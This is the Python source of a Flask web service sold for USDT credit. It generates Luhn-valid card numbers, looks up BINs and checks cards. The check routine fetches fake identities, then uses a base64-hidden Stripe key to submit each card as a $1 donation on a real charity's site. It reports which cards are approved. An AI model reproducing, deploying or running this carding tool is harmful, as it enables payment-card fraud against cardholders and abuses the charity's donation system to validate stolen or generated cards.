from flask import Flask, render_template, request, jsonify, session, redirect, url_for
import random
import asyncio
import aiohttp
import re
import csv
import base64
import os
from datetime import datetime
from urllib.parse import urlencode
from contextlib import contextmanager
from dotenv import load_dotenv
from fake_useragent import UserAgent
import libsql
from werkzeug.security import check_password_hash, generate_password_hash

PROJECT_ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
load_dotenv(os.path.join(PROJECT_ROOT, '.env'))

app = Flask(__name__)
app.secret_key = os.environ.get('SESSION_SECRET') or os.environ.get('SECRET_KEY')
app.config.update(
    SESSION_COOKIE_HTTPONLY=True,
    SESSION_COOKIE_SECURE=bool(os.environ.get('VERCEL')),
    SESSION_COOKIE_SAMESITE='Lax',
    PERMANENT_SESSION_LIFETIME=60 * 60 * 24 * 30,
)

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
DATABASE_PATH = os.path.join(BASE_DIR, '..', 'assets', 'bin_database.csv')

USERNAME_PATTERN = re.compile(r'^[A-Za-z0-9_.-]{3,32}$')

@contextmanager
def accounts_connection():
    database_url = os.environ.get('TURSO_DATABASE_URL')
    auth_token = os.environ.get('TURSO_AUTH_TOKEN')
    if not database_url or not auth_token:
        raise RuntimeError('TURSO_DATABASE_URL and TURSO_AUTH_TOKEN must be configured')

    connection = libsql.connect(database=database_url, auth_token=auth_token)
    try:
        connection.execute('''
        CREATE TABLE IF NOT EXISTS users (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            username TEXT NOT NULL,
            username_normalized TEXT NOT NULL UNIQUE,
            password_hash TEXT NOT NULL,
            created_at TEXT NOT NULL DEFAULT CURRENT_TIMESTAMP,
            balance_usdt REAL NOT NULL DEFAULT 0
        )
        ''')
        user_columns = {row[1] for row in connection.execute('PRAGMA table_info(users)').fetchall()}
        if 'balance_usdt' not in user_columns:
            connection.execute('ALTER TABLE users ADD COLUMN balance_usdt REAL NOT NULL DEFAULT 0')
        connection.execute('''
        CREATE TABLE IF NOT EXISTS recharge_keys (
            KeyID TEXT PRIMARY KEY,
            IsUsed INTEGER NOT NULL DEFAULT 0 CHECK (IsUsed IN (0, 1)),
            IsPersistent INTEGER NOT NULL DEFAULT 0 CHECK (IsPersistent IN (0, 1)),
            AmountUSDT REAL NOT NULL CHECK (AmountUSDT > 0),
            CreatedAt TEXT NOT NULL DEFAULT CURRENT_TIMESTAMP
        )
        ''')
        universal_key = os.environ.get('UNIVERSAL_RECHARGE_KEY', '').strip()
        if universal_key:
            connection.execute(
                'INSERT OR IGNORE INTO recharge_keys (KeyID, IsUsed, IsPersistent, AmountUSDT) VALUES (?, 0, 1, 100)',
                (universal_key,)
            )
        connection.commit()
        yield connection
        connection.commit()
    except Exception:
        connection.rollback()
        raise
    finally:
        connection.close()

def charge_usage(cost=0.10):
    cost = round(float(cost), 2)
    user_id = session.get('user_id')
    if not user_id:
        return None, (jsonify({'error': 'Sign in to use this tool.'}), 401)

    try:
        with accounts_connection() as connection:
            charge = connection.execute(
                'UPDATE users SET balance_usdt = ROUND(balance_usdt - ?, 2) '
                'WHERE id = ? AND ROUND(balance_usdt, 2) >= ?',
                (cost, user_id, cost)
            )
            if charge.rowcount != 1:
                user = connection.execute(
                    'SELECT balance_usdt FROM users WHERE id = ?', (user_id,)
                ).fetchone()
                if not user:
                    session.clear()
                    return None, (jsonify({'error': 'Your account could not be found. Sign in again.'}), 401)
                balance = float(user[0] or 0)
                return None, (jsonify({
                    'error': f'Insufficient balance. This item costs {cost:.2f} USDT.',
                    'balance': f'{balance:.2f} USDT'
                }), 402)

            balance = connection.execute(
                'SELECT balance_usdt FROM users WHERE id = ?', (user_id,)
            ).fetchone()[0]
            return float(balance), None
    except Exception:
        app.logger.exception('Usage charge failed')
        return None, (jsonify({'error': 'Could not check or update your balance. Please try again.'}), 503)

def _d(s):
    return base64.b64decode(s).decode('utf-8')

SUCCESS_KEYWORDS = [
    "succeeded", "payment-success", "successfully", "thank you for your support",
    "thank you", "membership confirmation", "thank you for your payment",
    "thank you for membership", "payment received", "your order has been received",
    "purchase successful"
]

def luhn_checksum(card_number):
    def digits_of(n):
        return [int(d) for d in str(n)]
    
    card_str = str(card_number)
    digits = digits_of(card_str)
    odd_digits = digits[-1::-2]
    even_digits = digits[-2::-2]
    
    checksum = sum(odd_digits)
    for d in even_digits:
        doubled = d * 2
        checksum += doubled if doubled < 10 else doubled - 9
    
    return checksum % 10

def calculate_luhn(partial):
    partial_str = str(partial)
    for check_digit in range(10):
        if luhn_checksum(partial_str + str(check_digit)) == 0:
            return check_digit
    return 0

def generate_card(bin_prefix, month=None, year=None, cvv=None):
    if not bin_prefix:
        bin_prefix = "4242"
    
    bin_prefix = str(bin_prefix).lower()
    bin_prefix = ''.join([str(random.randint(0, 9)) if c == 'x' else c for c in bin_prefix])
    
    bin_prefix = bin_prefix.ljust(6, '4')
    if len(bin_prefix) > 15:
        bin_prefix = bin_prefix[:15]
    
    max_attempts = 100
    card_number = None
    
    for attempt in range(max_attempts):
        remaining_length = 15 - len(bin_prefix)
        if remaining_length < 0:
            remaining_length = 0
        random_digits = ''.join([str(random.randint(0, 9)) for _ in range(remaining_length)])
        partial_card = bin_prefix + random_digits
        
        check_digit = calculate_luhn(partial_card)
        card_number = partial_card + str(check_digit)
        
        if luhn_checksum(card_number) == 0:
            break
        
        if attempt == max_attempts - 1:
            raise ValueError("Failed to generate valid Luhn card number")
    
    if not month:
        month = str(random.randint(1, 12)).zfill(2)
    else:
        month = str(month).zfill(2)
    
    current_year = datetime.now().year
    if not year:
        year = str(random.randint(current_year, current_year + 5))
    else:
        year = str(year)
        if len(str(year)) == 2:
            year = '20' + str(year)
    
    if int(year) < current_year:
        year = str(current_year)
    
    if not cvv:
        cvv = str(random.randint(100, 999))
    else:
        cvv = str(cvv).zfill(3)
    
    return f"{card_number}|{month}|{year}|{cvv}"

def generate_bin(card_type):
    card_type_bins = {
        'visa': ['4'],
        'mastercard': ['51', '52', '53', '54', '55', '2221', '2222', '2223', '2224', '2225', '2226', '2227', '2228', '2229', '223', '224', '225', '226', '227', '228', '229', '23', '24', '25', '26', '270', '271', '2720'],
        'amex': ['34', '37'],
        'discover': ['6011', '622126', '622127', '622128', '622129', '62213', '62214', '62215', '62216', '62217', '62218', '62219', '6222', '6223', '6224', '6225', '6226', '6227', '6228', '6229', '644', '645', '646', '647', '648', '649', '65']
    }
    
    bin_prefixes = card_type_bins.get(card_type, ['4'])
    selected_prefix = random.choice(bin_prefixes)
    
    bin_length = 6
    remaining_length = bin_length - len(selected_prefix)
    random_digits = ''.join([str(random.randint(0, 9)) for _ in range(remaining_length)])
    
    return selected_prefix + random_digits

def get_total_bins():
    try:
        with open(DATABASE_PATH, 'r', encoding='utf-8') as file:
            return sum(1 for line in file) - 1
    except:
        return 0

def lookup_bin(bin_number):
    try:
        with open(DATABASE_PATH, 'r', encoding='utf-8') as file:
            csv_reader = csv.DictReader(file)
            for row in csv_reader:
                if row['BIN'] == str(bin_number):
                    return {
                        'bin': row['BIN'],
                        'brand': row['Brand'],
                        'type': row['Type'],
                        'category': row['Category'],
                        'issuer': row['Issuer'],
                        'country': row['CountryName']
                    }
        return None
    except Exception as e:
        return None

def get_random_bin_from_database(card_type):
    try:
        with open(DATABASE_PATH, 'r', encoding='utf-8') as file:
            csv_reader = csv.DictReader(file)
            matching_bins = []
            
            for row in csv_reader:
                brand = row['Brand'].lower()
                bin_num = row.get('BIN', '').strip()
                type_val = row.get('Type', '').strip()
                category = row.get('Category', '').strip()
                issuer = row.get('Issuer', '').strip()
                country = row.get('CountryName', '').strip()
                
                if not all([bin_num, brand, type_val, category, issuer, country]):
                    continue
                
                if 'n/a' in brand.lower() or 'n/a' in type_val.lower() or 'n/a' in category.lower() or 'n/a' in issuer.lower() or 'n/a' in country.lower():
                    continue
                
                if card_type == 'visa' and 'visa' in brand:
                    matching_bins.append(row)
                elif card_type == 'mastercard' and 'mastercard' in brand:
                    matching_bins.append(row)
                elif card_type == 'amex' and ('american express' in brand or 'amex' in brand):
                    matching_bins.append(row)
                elif card_type == 'discover' and 'discover' in brand:
                    matching_bins.append(row)
            
            if matching_bins:
                selected = random.choice(matching_bins)
                return {
                    'bin': selected['BIN'],
                    'brand': selected['Brand'],
                    'type': selected['Type'],
                    'category': selected['Category'],
                    'issuer': selected['Issuer'],
                    'country': selected['CountryName']
                }
        return None
    except Exception as e:
        return None

async def http_request(data, options):
    headers = options.get('CustomHeaders', {})
    cookies = options.get('CustomCookies', {})
    timeout = options.get('TimeoutMilliseconds', 15000) / 1000
    
    async with aiohttp.ClientSession() as session:
        try:
            if options['Method'] == 'GET':
                async with session.get(
                    options['Url'],
                    headers=headers,
                    cookies=cookies,
                    timeout=timeout,
                    allow_redirects=options.get('AutoRedirect', True),
                    max_redirects=options.get('MaxNumberOfRedirects', 8)
                ) as response:
                    if options.get('ReadResponseContent', True):
                        data['SOURCE'] = await response.text()
                    return response
            elif options['Method'] == 'POST':
                async with session.post(
                    options['Url'],
                    headers=headers,
                    cookies=cookies,
                    data=options.get('Content', ''),
                    timeout=timeout,
                    allow_redirects=options.get('AutoRedirect', True),
                    max_redirects=options.get('MaxNumberOfRedirects', 8)
                ) as response:
                    if options.get('ReadResponseContent', True):
                        data['SOURCE'] = await response.text()
                    return response
        except Exception as e:
            data['STATUS'] = 'ERROR'
            return None

def parse_between_strings(data, source, start, end, case_sensitive=True, default="", regex_escape=False, use_regex=False):
    try:
        if not case_sensitive:
            source = source.lower()
            start = start.lower()
            end = end.lower()
        
        if use_regex:
            pattern = f"{re.escape(start) if regex_escape else start}(.*?){re.escape(end) if regex_escape else end}"
            match = re.search(pattern, source, re.DOTALL)
            return match.group(1) if match else default
        else:
            start_idx = source.find(start) + len(start)
            end_idx = source.find(end, start_idx)
            if start_idx == -1 or end_idx == -1:
                return default
            return source[start_idx:end_idx]
    except Exception as e:
        return default

def random_user_agent(data, platform='all'):
    ua = UserAgent()
    return ua.random

def to_lowercase(data, string):
    return string.lower()

def check_condition(source, comparison, value):
    if comparison == 'Contains':
        return value in source.lower()
    return False

def parse_card_input(card_input):
    try:
        card_number, month, year, cvv = card_input.strip().split('|')
        return {
            'cc': card_number,
            'month': month,
            'year': year,
            'cvv': cvv
        }
    except ValueError:
        return None

async def process_card(data, card):
    data['input'] = card
    data['ExecutingBlock'] = "Http Request"
    await http_request(data, {
        'Content': '',
        'ContentType': 'application/x-www-form-urlencoded',
        'UrlEncodeContent': False,
        'Url': 'https://randomuser.me/api/',
        'Method': 'GET',
        'AutoRedirect': True,
        'MaxNumberOfRedirects': 8,
        'ReadResponseContent': True,
        'AbsoluteUriInFirstLine': False,
        'HttpLibrary': 'aiohttp',
        'SecurityProtocol': 'SystemDefault',
        'CustomCookies': {},
        'CustomHeaders': {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36',
            'Pragma': 'no-cache',
            'Accept': '*/*',
            'Accept-Language': 'en-US,en;q=0.8'
        },
        'TimeoutMilliseconds': 15000,
        'HttpVersion': '1.1',
        'CodePagesEncoding': '',
        'AlwaysSendContent': False,
        'DecodeHtml': False,
        'UseCustomCipherSuites': False,
        'CustomCipherSuites': []
    })
    
    data['ExecutingBlock'] = "Random User Agent"
    id = random_user_agent(data, 'all')
    data['id'] = id
    
    data['ExecutingBlock'] = "Parse"
    first = parse_between_strings(data, data.get('SOURCE', ''), '{"title":"Mr","first":"', '",', True, "", "", False)
    data['first'] = first
    
    last = parse_between_strings(data, data.get('SOURCE', ''), '"last":"', '"},', True, "", "", False)
    data['last'] = last
    
    street = parse_between_strings(data, data.get('SOURCE', ''), ',"name":"', '"},', True, "", "", False)
    data['street'] = street
    
    city = parse_between_strings(data, data.get('SOURCE', ''), ',"city":"', '",', True, "", "", False)
    data['city'] = city
    
    state = parse_between_strings(data, data.get('SOURCE', ''), ',"state":"', '",', True, "", "", False)
    data['state'] = state
    
    zip = parse_between_strings(data, data.get('SOURCE', ''), '"postcode":', ',"', True, "", "", False)
    data['zip'] = zip
    
    phone = parse_between_strings(data, data.get('SOURCE', ''), '"phone":"', '",', True, "", "", False)
    data['phone'] = phone
    
    email = parse_between_strings(data, data.get('SOURCE', ''), ',"email":"', '",', True, "", "", False)
    data['email'] = email
    
    country = parse_between_strings(data, data.get('SOURCE', ''), ',"nat":"', '"}]', True, "", "", False)
    data['country'] = country
    
    data['ExecutingBlock'] = "Http Request"
    await http_request(data, {
        'Content': '',
        'ContentType': 'application/x-www-form-urlencoded',
        'UrlEncodeContent': False,
        'Url': 'https://www.charitywater.org/',
        'Method': 'GET',
        'AutoRedirect': True,
        'MaxNumberOfRedirects': 8,
        'ReadResponseContent': True,
        'AbsoluteUriInFirstLine': False,
        'HttpLibrary': 'aiohttp',
        'SecurityProtocol': 'SystemDefault',
        'CustomCookies': {'countrypreference': 'US'},
        'CustomHeaders': {
            'Host': 'www.charitywater.org',
            'User-Agent': data['id'],
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'gzip, deflate, br',
            'Referer': 'https://www.google.com/',
            'Connection': 'keep-alive',
            'Cookie': 'countrypreference=US',
            'Upgrade-Insecure-Requests': '1',
            'Sec-Fetch-Dest': 'document',
            'Sec-Fetch-Mode': 'navigate',
            'Sec-Fetch-Site': 'cross-site',
            'Sec-Fetch-User': '?1',
            'Priority': 'u=0, i'
        },
        'TimeoutMilliseconds': 15000,
        'HttpVersion': '1.1',
        'CodePagesEncoding': '',
        'AlwaysSendContent': False,
        'DecodeHtml': False,
        'UseCustomCipherSuites': False,
        'CustomCipherSuites': []
    })
    print(data.get('SOURCE', ''))
    print("--------------------------------")
    data['ExecutingBlock'] = "Parse"
    csrf = parse_between_strings(data, data.get('SOURCE', ''), '<meta name="csrf-token" content="', '" />', True, "", "", False)
    data['csrf'] = csrf
    
    data['ExecutingBlock'] = "Http Request"
    content = urlencode({
        'type': 'card',
        'billing_details[address][postal_code]': data.get('zip', ''),
        'billing_details[address][city]': data.get('city', ''),
        'billing_details[address][country]': data.get('country', ''),
        'billing_details[address][line1]': data.get('street', ''),
        'billing_details[email]': data.get('email', ''),
        'billing_details[name]': data.get('last', ''),
        'card[number]': data['input']['cc'],
        'card[cvc]': data['input']['cvv'],
        'card[exp_month]': data['input']['month'],
        'card[exp_year]': data['input']['year'],
        'guid': '47226fe6-5118-4185-baae-6ddf56838776c8668b',
        'muid': '329fc56d-bbae-424c-bf8a-4fef0b88bc7b1643e3',
        'sid': '08a453e7-95d8-4c09-b8ea-40681b51c1e3969172',
        'pasted_fields': 'number',
        'payment_user_agent': 'stripe.js/6cb3d73f56; stripe-js-v3/6cb3d73f56; card-element',
        'referrer': 'https://www.charitywater.org',
        'time_on_page': '33933',
        'client_attribution_metadata[client_session_id]': '23d99d1e-1ada-4b96-a566-e6340fd2432a',
        'client_attribution_metadata[merchant_integration_source]': 'elements',
        'client_attribution_metadata[merchant_integration_subtype]': 'card-element',
        'client_attribution_metadata[merchant_integration_version]': '2017',
        'key': _d('cGtfbGl2ZV81MTA0OUhtNFFGYUd5Y2dSS09JYnVwUnc3cmY2NUZKRVNtUHFXWms5SnRwZjJZQ3Z4bmpNQUZYN2RPUEFnb3h2OU0yd3doaTVPd0ZCeDFFenVvVHhOekxKRDAwVmlCYk12a1E=')
    })
    
    await http_request(data, {
        'Content': content,
        'ContentType': 'application/x-www-form-urlencoded',
        'UrlEncodeContent': False,
        'Url': 'https://api.stripe.com/v1/payment_methods',
        'Method': 'POST',
        'AutoRedirect': True,
        'MaxNumberOfRedirects': 8,
        'ReadResponseContent': True,
        'AbsoluteUriInFirstLine': False,
        'HttpLibrary': 'aiohttp',
        'SecurityProtocol': 'SystemDefault',
        'CustomCookies': {},
        'CustomHeaders': {
            'Host': 'api.stripe.com',
            'User-Agent': data['id'],
            'Accept': 'application/json',
            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'gzip, deflate, br',
            'Referer': 'https://js.stripe.com/',
            'Content-Type': 'application/x-www-form-urlencoded',
            'Origin': 'https://js.stripe.com',
            'Sec-Fetch-Dest': 'empty',
            'Sec-Fetch-Mode': 'cors',
            'Sec-Fetch-Site': 'same-site',
            'Priority': 'u=4'
        },
        'TimeoutMilliseconds': 15000,
        'HttpVersion': '1.1',
        'CodePagesEncoding': '',
        'AlwaysSendContent': False,
        'DecodeHtml': False,
        'UseCustomCipherSuites': False,
        'CustomCipherSuites': []
    })
    
    data['ExecutingBlock'] = "Parse"
    stripe_id = parse_between_strings(data, data.get('SOURCE', ''), '"id": "', '",', True, "", "", False)
    data['stripe_id'] = stripe_id
    
    data['ExecutingBlock'] = "To Lowercase"
    c = to_lowercase(data, data.get('country', 'us'))
    data['c'] = c
    
    data['ExecutingBlock'] = "Http Request"
    content = urlencode({
        'country': data.get('c', 'us'),
        'payment_intent[email]': data.get('email', ''),
        'payment_intent[amount]': '1',
        'payment_intent[currency]': 'usd',
        'payment_intent[metadata][donation_kind]': 'water',
        'payment_intent[payment_method]': data.get('stripe_id', ''),
        'payment_intent[setup_future_usage]': 'off_session',
        'disable_existing_subscription_check': 'false',
        'donation_form[amount]': '6',
        'donation_form[anonymous]': 'true',
        'donation_form[comment]': '',
        'donation_form[display_name]': '',
        'donation_form[email]': data.get('email', ''),
        'donation_form[name]': data.get('last', ''),
        'donation_form[payment_gateway_token]': '',
        'donation_form[payment_monthly_subscription]': 'false',
        'donation_form[surname]': data.get('first', ''),
        'donation_form[campaign_id]': 'a5826748-d59d-4f86-a042-1e4c030720d5',
        'donation_form[setup_intent_id]': '',
        'donation_form[subscription_period]': 'once',
        'donation_form[metadata][donation_kind]': 'water',
        'donation_form[metadata][email_consent_granted]': 'false',
        'donation_form[metadata][full_donate_page_url]': 'https://www.charitywater.org/',
        'donation_form[metadata][phone_number]': '',
        'donation_form[metadata][plaid_account_id]': '',
        'donation_form[metadata][plaid_public_token]': '',
        'donation_form[metadata][uk_eu_ip]': 'false',
        'donation_form[metadata][url_params][touch_type]': '1',
        'donation_form[metadata][session_url_params][touch_type]': '1',
        'donation_form[metadata][with_saved_payment]': 'false',
        'donation_form[address][address_line_1]': data.get('street', ''),
        'donation_form[address][address_line_2]': '',
        'donation_form[address][city]': data.get('city', ''),
        'donation_form[address][country]': '',
        'donation_form[address][zip]': data.get('zip', ''),
        'subscription[amount]': '1',
        'subscription[country]': 'us',
        'subscription[email]': data.get('email', ''),
        'subscription[full_name]': data.get('last', ''),
        'subscription[is_annual]': 'false'
    })
    
    await http_request(data, {
        'Content': content,
        'ContentType': 'application/x-www-form-urlencoded',
        'UrlEncodeContent': False,
        'Url': 'https://www.charitywater.org/donate/stripe',
        'Method': 'POST',
        'AutoRedirect': True,
        'MaxNumberOfRedirects': 8,
        'ReadResponseContent': True,
        'AbsoluteUriInFirstLine': False,
        'HttpLibrary': 'aiohttp',
        'SecurityProtocol': 'SystemDefault',
        'CustomCookies': {},
        'CustomHeaders': {
            'Host': 'www.charitywater.org',
            'User-Agent': data['id'],
            'Accept': '*/*',
            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'gzip, deflate, br',
            'Referer': 'https://www.charitywater.org/',
            'X-Csrf-Token': data.get('csrf', ''),
            'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'X-Requested-With': 'XMLHttpRequest',
            'Origin': 'https://www.charitywater.org',
            'Connection': 'keep-alive',
            'Sec-Fetch-Dest': 'empty',
            'Sec-Fetch-Mode': 'cors',
            'Sec-Fetch-Site': 'same-origin'
        },
        'TimeoutMilliseconds': 15000,
        'HttpVersion': '1.1',
        'CodePagesEncoding': '',
        'AlwaysSendContent': False,
        'DecodeHtml': False,
        'UseCustomCipherSuites': False,
        'CustomCipherSuites': []
    })
    
    data['ExecutingBlock'] = "Parse"
    source = data.get('SOURCE', '')
    source_lower = source.lower()
    
    # Check if response contains redirectUrl (indicates success)
    if 'redirecturl' in source_lower and '/thank-you' in source_lower:
        data['STATUS'] = 'SUCCESS'
        return {
            'card': f"{card['cc']}|{card['month']}|{card['year']}|{card['cvv']}", 
            'status': 'SUCCESS', 
            'message': 'Approved ✓ - $1 charged successfully',
            'response': source[:500]
        }
    
    # Try to parse error message from Stripe response
    message = parse_between_strings(data, source, '"message":"', '"', True, "", "", False)
    
    # If no message found, try alternate parsing
    if not message or message == 'Url':
        message = parse_between_strings(data, source, '{"message":"', '",', True, "", "", False)
    
    # If still no message, try to get error description
    if not message or message == 'Url':
        message = parse_between_strings(data, source, '"error":{"message":"', '"', True, "", "", False)
    
    data['Message'] = message
    
    data['ExecutingBlock'] = "Keycheck"
    
    # Check for decline/failure keywords
    if (check_condition(source_lower, 'Contains', 'your card was declined') or
        check_condition(source_lower, 'Contains', 'incorrect_number') or
        check_condition(source_lower, 'Contains', 'card_declined') or
        check_condition(source_lower, 'Contains', 'your card does not support this type of purchase') or
        check_condition(source_lower, 'Contains', 'insufficient funds') or
        check_condition(source_lower, 'Contains', 'insufficient_funds') or
        check_condition(source_lower, 'Contains', 'card was declined') or
        check_condition(source_lower, 'Contains', 'declined')):
        data['STATUS'] = 'FAIL'
        return {
            'card': f"{card['cc']}|{card['month']}|{card['year']}|{card['cvv']}", 
            'status': 'FAIL', 
            'message': message or 'Card Declined ✗',
            'response': source[:500]
        }
    
    # Check for success keywords
    elif any(check_condition(source_lower, 'Contains', keyword) for keyword in SUCCESS_KEYWORDS):
        data['STATUS'] = 'SUCCESS'
        return {
            'card': f"{card['cc']}|{card['month']}|{card['year']}|{card['cvv']}", 
            'status': 'SUCCESS', 
            'message': message or 'Approved ✓ - $1 charged successfully',
            'response': source[:500]
        }
    
    # Unknown response
    else:
        data['STATUS'] = 'UNKNOWN'
        return {
            'card': f"{card['cc']}|{card['month']}|{card['year']}|{card['cvv']}", 
            'status': 'UNKNOWN', 
            'message': message or f'Unknown Response: {source[:200]}',
            'response': source[:500]
        }

@app.route('/')
def index():
    return render_template('login.html')

@app.route('/user')
def user_page():
    user_id = session.get('user_id')
    if not user_id:
        return redirect(url_for('index'))

    try:
        with accounts_connection() as connection:
            user = connection.execute(
                'SELECT username, created_at, balance_usdt FROM users WHERE id = ?',
                (user_id,)
            ).fetchone()
    except Exception:
        app.logger.exception('User profile lookup failed')
        return render_template('user.html', error_message='Your account details are temporarily unavailable.'), 503

    if not user:
        session.clear()
        return redirect(url_for('index'))

    return render_template(
        'user.html',
        username=user[0],
        created_at=f'{user[1]} UTC',
        balance=f'{float(user[2] or 0):.2f} USDT'
    )

@app.route('/login')
def login_page():
    return render_template('login.html')

@app.route('/logout', methods=['POST'])
def logout():
    session.clear()
    return redirect(url_for('index'))

@app.route('/dashboard')
def dashboard():
    if not session.get('user_id'):
        return redirect(url_for('index'))
    return render_template('dashboard.html')

@app.route('/api/signup', methods=['POST'])
def signup():
    data = request.get_json(silent=True) or {}
    username = data.get('username', '')
    password = data.get('password', '')
    confirm_password = data.get('confirmPassword', '')

    if not isinstance(username, str) or not USERNAME_PATTERN.fullmatch(username):
        return jsonify({'error': 'Username must be 3–32 characters and use only letters, numbers, dots, hyphens, or underscores.'}), 400
    if not isinstance(password, str) or len(password) < 8 or len(password) > 1024:
        return jsonify({'error': 'Password must be at least 8 characters.'}), 400
    if password != confirm_password:
        return jsonify({'error': 'Passwords do not match.'}), 400

    normalized_username = username.lower()
    try:
        with accounts_connection() as connection:
            cursor = connection.execute(
                'INSERT OR IGNORE INTO users (username, username_normalized, password_hash) VALUES (?, ?, ?)',
                (username, normalized_username, generate_password_hash(password))
            )
            if cursor.rowcount == 0:
                return jsonify({'error': 'That username is already taken.'}), 409
    except Exception:
        app.logger.exception('Account sign-up failed')
        return jsonify({'error': 'Sign-up is temporarily unavailable. Check the Turso configuration.'}), 503

    return jsonify({'message': 'Account created. You can sign in now.'}), 201

@app.route('/api/redeem-key', methods=['POST'])
def redeem_key():
    user_id = session.get('user_id')
    if not user_id:
        return jsonify({'error': 'Sign in before redeeming a key.'}), 401

    data = request.get_json(silent=True) or {}
    key_id = data.get('key_id', '')
    if not isinstance(key_id, str) or not key_id.strip() or len(key_id.strip()) > 128:
        return jsonify({'error': 'Enter a valid key.'}), 400
    key_id = key_id.strip()

    try:
        with accounts_connection() as connection:
            user = connection.execute('SELECT id FROM users WHERE id = ?', (user_id,)).fetchone()
            if not user:
                session.clear()
                return jsonify({'error': '账号不存在. 请重新登录.'}), 401

            key = connection.execute(
                'SELECT IsUsed, IsPersistent, AmountUSDT FROM recharge_keys WHERE KeyID = ?',
                (key_id,)
            ).fetchone()
            if not key:
                return jsonify({'error': 'Key不存在.'}), 404

            is_used, is_persistent, amount = bool(key[0]), bool(key[1]), float(key[2])
            if is_used and not is_persistent:
                return jsonify({'error': 'Key已使用.'}), 409

            if not is_persistent:
                updated_key = connection.execute(
                    'UPDATE recharge_keys SET IsUsed = 1 WHERE KeyID = ? AND IsUsed = 0 AND IsPersistent = 0',
                    (key_id,)
                )
                if updated_key.rowcount != 1:
                    return jsonify({'error': 'Key已使用.'}), 409

            updated_user = connection.execute(
                'UPDATE users SET balance_usdt = balance_usdt + ? WHERE id = ?',
                (amount, user_id)
            )
            if updated_user.rowcount != 1:
                raise RuntimeError('无法更新账号余额')

            new_balance = connection.execute(
                'SELECT balance_usdt FROM users WHERE id = ?', (user_id,)
            ).fetchone()[0]
    except Exception:
        app.logger.exception('充值Key失败')
        return jsonify({'error': '充值Key暂时不可用. 检查Turso配置.'}), 503

    return jsonify({
        'message': f'{amount:g} USDT 已添加到余额.',
        'balance': f'{float(new_balance):.2f} USDT'
    })

@app.route('/api/login', methods=['POST'])
def login():
    if not app.secret_key:
        return jsonify({'error': 'SESSION_SECRET is not configured on the server.'}), 503

    data = request.get_json(silent=True) or {}
    username = data.get('username', '')
    password = data.get('password', '')
    if not isinstance(username, str) or not isinstance(password, str) or not username or not password:
        return jsonify({'error': 'Enter your username and password.'}), 400

    try:
        with accounts_connection() as connection:
            user = connection.execute(
                'SELECT id, username, password_hash FROM users WHERE username_normalized = ?',
                (username.strip().lower(),)
            ).fetchone()
    except Exception:
        app.logger.exception('登录查询失败')
        return jsonify({'error': '登录暂时不可用. 检查Turso配置.'}), 503

    if not user or not check_password_hash(user[2], password):
        return jsonify({'error': '账号或密码错误.'}), 401

    session.clear()
    session.permanent = True
    session['user_id'] = user[0]
    session['username'] = user[1]
    return jsonify({'message': '登录成功.'})

@app.route('/generate', methods=['POST'])
def generate():
    data = request.json
    bin_input = data.get('bin', '')
    month = data.get('month', None)
    year = data.get('year', None)
    cvv = data.get('cvv', None)
    
    if '|' in bin_input:
        parts = bin_input.split('|')
        bin_prefix = parts[0]
        if len(parts) > 1 and parts[1].strip():
            month = parts[1].strip()
        if len(parts) > 2 and parts[2].strip():
            year = parts[2].strip()
        if len(parts) > 3 and parts[3].strip():
            cvv = parts[3].strip()
    else:
        bin_prefix = bin_input
    
    if month == '':
        month = None
    if year == '':
        year = None
    if cvv == '':
        cvv = None
    
    if year and len(str(year)) == 2:
        year = '20' + str(year)

    balance, charge_error = charge_usage()
    if charge_error:
        return charge_error
    
    card = generate_card(bin_prefix, month, year, cvv)
    return jsonify({'card': card, 'balance': f'{balance:.2f} USDT'})

@app.route('/generate_bin', methods=['POST'])
def generate_bin_route():
    data = request.json
    card_type = data.get('card_type', 'visa')
    generation_mode = data.get('mode', 'random')
    
    if generation_mode == 'database':
        bin_data = get_random_bin_from_database(card_type)
        if bin_data:
            return jsonify(bin_data)
        else:
            return jsonify({'error': 'No matching BINs found in database'}), 404
    else:
        bin_number = generate_bin(card_type)
        return jsonify({'bin': bin_number})

@app.route('/check_bin', methods=['POST'])
def check_bin_route():
    data = request.json
    bin_number = data.get('bin', '')

    if not isinstance(bin_number, str) or not re.fullmatch(r'\d{6}', bin_number):
        return jsonify({'error': 'Enter a valid six-digit BIN.'}), 400

    balance, charge_error = charge_usage()
    if charge_error:
        return charge_error
    
    result = lookup_bin(bin_number)
    total_bins = get_total_bins()
    
    if result:
        result['total_database'] = total_bins
        result['balance'] = f'{balance:.2f} USDT'
        return jsonify(result)
    else:
        return jsonify({'error': 'BIN not found', 'total_database': total_bins, 'balance': f'{balance:.2f} USDT'}), 404

@app.route('/check', methods=['POST'])
def check_card():
    data = request.json
    card_data = data.get('card', '')
    mode = data.get('mode', 'full')
    if mode not in ('full', 'bare'):
        return jsonify({'status': 'error', 'message': 'Invalid check mode.', 'card': card_data}), 400
    
    card = parse_card_input(card_data)
    if not card:
        return jsonify({'status': 'error', 'message': 'Invalid card format', 'card': card_data})

    balance, charge_error = charge_usage(0.08 if mode == 'bare' else 0.10)
    if charge_error:
        return charge_error
    
    loop = asyncio.new_event_loop()
    asyncio.set_event_loop(loop)
    result = loop.run_until_complete(process_card({}, card))
    loop.close()
    
    result['balance'] = f'{balance:.2f} USDT'
    return jsonify(result)

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000, debug=True)
